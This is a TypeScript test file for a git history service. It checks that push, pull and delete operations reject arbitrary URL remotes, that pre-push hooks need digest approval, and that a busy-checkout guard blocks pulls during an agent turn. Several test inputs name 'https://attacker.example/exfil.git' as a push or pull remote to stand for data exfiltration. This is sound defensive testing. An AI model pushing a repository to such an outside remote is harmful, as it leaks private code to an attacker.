import * as NodeCrypto from "@effect/platform-node/NodeCrypto";
import * as NodeServices from "@effect/platform-node/NodeServices";
import * as HostProcess from "@t3tools/shared/HostProcess";
import { expect, it } from "@effect/vitest";
import { Effect, FileSystem, Layer, Path } from "effect";
import * as ServerConfig from "../config.ts";
import * as GitVcsDriver from "../vcs/GitVcsDriver.ts";
import * as GitHistory from "./GitHistory.ts";

const TestLayer = GitHistory.layer.pipe(
  Layer.provideMerge(GitVcsDriver.layer),
  Layer.provideMerge(ServerConfig.layerTest(process.cwd(), { prefix: "git-history-remote-test-" })),
  Layer.provideMerge(Layer.mergeAll(NodeServices.layer, NodeCrypto.layer)),
);

const runGit = (cwd: string, args: readonly string[]) =>
  Effect.flatMap(GitVcsDriver.GitVcsDriver, (git) =>
    git.execute({
      operation: "GitHistoryRemoteTest",
      cwd,
      args,
      timeoutMs: 15_000,
    }),
  );

const initCloneWithBareOrigin = Effect.gen(function* () {
  const fs = yield* FileSystem.FileSystem;
  const path = yield* Path.Path;
  const base = yield* fs.makeTempDirectoryScoped({ prefix: "t3-git-remote-ops-" });
  const remoteDir = path.join(base, "origin.git");
  const cloneDir = path.join(base, "clone");

  yield* runGit(base, ["init", "--bare", "--initial-branch=main", remoteDir]);
  yield* runGit(base, ["clone", remoteDir, cloneDir]);
  yield* runGit(cloneDir, ["config", "user.name", "Ada Lovelace"]);
  yield* runGit(cloneDir, ["config", "user.email", "ada@example.test"]);
  yield* fs.writeFileString(path.join(cloneDir, "readme.txt"), "initial\n");
  yield* runGit(cloneDir, ["add", "readme.txt"]);
  yield* runGit(cloneDir, ["commit", "-m", "Initial commit"]);
  yield* runGit(cloneDir, ["push", "-u", "origin", "main"]);

  return { base, remoteDir, cloneDir, fs, path };
});

const withIsolatedGitHome = <A, E, R>(
  effect: (fixture: {
    readonly base: string;
    readonly remoteDir: string;
    readonly cloneDir: string;
    readonly fs: FileSystem.FileSystem;
    readonly path: Path.Path;
  }) => Effect.Effect<A, E, R>,
) =>
  Effect.gen(function* () {
    const hostEnv = yield* HostProcess.Environment;
    const fs = yield* FileSystem.FileSystem;
    const home = yield* fs.makeTempDirectoryScoped({ prefix: "t3-git-remote-home-" });
    return yield* Effect.flatMap(initCloneWithBareOrigin, effect).pipe(
      Effect.provideService(HostProcess.Environment, {
        ...hostEnv,
        HOME: home,
        XDG_CONFIG_HOME: home,
        GIT_CONFIG_NOSYSTEM: "1",
      }),
    );
  });

it.layer(TestLayer)("GitHistory remote sync, SSRF guards, push hooks, and idle guard", (it) => {
  it.effect(
    "rejects arbitrary URL remotes on push, pull, and deleteRef while allowing configured remotes",
    () =>
      withIsolatedGitHome(({ cloneDir, remoteDir, fs, path }) =>
        Effect.gen(function* () {
          const history = yield* GitHistory.GitHistory;

          // Arbitrary URL remotes must fail with invalidRemote (SSRF / exfiltration guard).
          const pushUrlErr = yield* Effect.flip(
            history.mutate({
              cwd: cloneDir,
              action: {
                kind: "push",
                remote: "https://attacker.example/exfil.git",
                branch: "main",
              },
            }),
          );
          expect(pushUrlErr.reason).toBe("invalidRemote");

          const pullUrlErr = yield* Effect.flip(
            history.mutate({
              cwd: cloneDir,
              action: {
                kind: "pull",
                remote: "https://attacker.example/exfil.git",
                branch: "main",
              },
            }),
          );
          expect(pullUrlErr.reason).toBe("invalidRemote");

          const deleteUrlErr = yield* Effect.flip(
            history.mutate({
              cwd: cloneDir,
              action: {
                kind: "deleteRef",
                refKind: "remote",
                remote: "https://attacker.example/exfil.git",
                name: "main",
              },
            }),
          );
          expect(deleteUrlErr.reason).toBe("invalidRemote");

          // Push an inactive branch while HEAD stays on main, then delete the remote branch.
          yield* runGit(cloneDir, ["checkout", "-b", "feature/topic"]);
          yield* fs.writeFileString(path.join(cloneDir, "topic.txt"), "topic\n");
          yield* runGit(cloneDir, ["add", "topic.txt"]);
          yield* runGit(cloneDir, ["commit", "-m", "Add topic"]);
          yield* runGit(cloneDir, ["checkout", "main"]);

          const pushedTopic = yield* history.mutate({
            cwd: cloneDir,
            action: {
              kind: "push",
              remote: "origin",
              branch: "feature/topic",
              setUpstream: true,
            },
          });
          expect(pushedTopic.status).toBe("ok");

          const remoteBranches = yield* runGit(remoteDir, [
            "--git-dir=.",
            "for-each-ref",
            "--format=%(refname:short)",
            "refs/heads/feature/topic",
          ]);
          expect(remoteBranches.stdout.trim()).toBe("feature/topic");

          const deletedRemote = yield* history.mutate({
            cwd: cloneDir,
            action: {
              kind: "deleteRef",
              refKind: "remote",
              name: "origin/feature/topic",
            },
          });
          expect(deletedRemote.status).toBe("ok");

          const remoteAfterDelete = yield* runGit(remoteDir, [
            "--git-dir=.",
            "for-each-ref",
            "--format=%(refname:short)",
            "refs/heads/feature/topic",
          ]);
          expect(remoteAfterDelete.stdout.trim()).toBe("");
        }),
      ),
  );

  it.effect(
    "requires approval for pre-push hooks, rejects stale digests on modified hooks, and runs checkout guard inside lease",
    () =>
      withIsolatedGitHome(({ cloneDir, fs, path }) =>
        Effect.gen(function* () {
          const history = yield* GitHistory.GitHistory;

          const hookPath = path.join(cloneDir, ".git", "hooks", "pre-push");
          yield* fs.writeFileString(hookPath, "#!/bin/sh\nexit 0\n");
          yield* fs.chmod(hookPath, 0o755);

          yield* fs.writeFileString(path.join(cloneDir, "readme.txt"), "updated\n");
          const committed = yield* history.mutate({
            cwd: cloneDir,
            action: { kind: "commit", message: "Update readme", paths: ["readme.txt"] },
          });
          expect(committed.status).toBe("ok");

          const unapproved = yield* history.mutate({
            cwd: cloneDir,
            action: { kind: "push" },
          });
          expect(unapproved.status).toBe("push_hooks_unapproved");
          const firstDigest = unapproved.unapprovedPushHooks?.digest;
          expect(firstDigest).toBeTruthy();

          // Modify the hook before re-submitting with the old digest -> TOCTOU guard returns push_hooks_unapproved!
          yield* fs.writeFileString(hookPath, "#!/bin/sh\necho changed\nexit 0\n");
          const staleAttempt = yield* history.mutate({
            cwd: cloneDir,
            action: { kind: "push", approvedPushHooksDigest: firstDigest },
          });
          expect(staleAttempt.status).toBe("push_hooks_unapproved");
          const secondDigest = staleAttempt.unapprovedPushHooks?.digest;
          expect(secondDigest).not.toBe(firstDigest);

          const approved = yield* history.mutate({
            cwd: cloneDir,
            action: { kind: "push", approvedPushHooksDigest: secondDigest },
          });
          expect(approved.status).toBe("ok");

          // Guard callback runs inside lease and blocks working-tree mutation when busy.
          const guardedPull = yield* history.mutate(
            { cwd: cloneDir, action: { kind: "pull" } },
            () => Effect.succeed("Checkout is busy running an active agent turn."),
          );
          expect(guardedPull.status).toBe("failed");
          expect(guardedPull.message).toContain("active agent turn");
        }),
      ),
  );
});
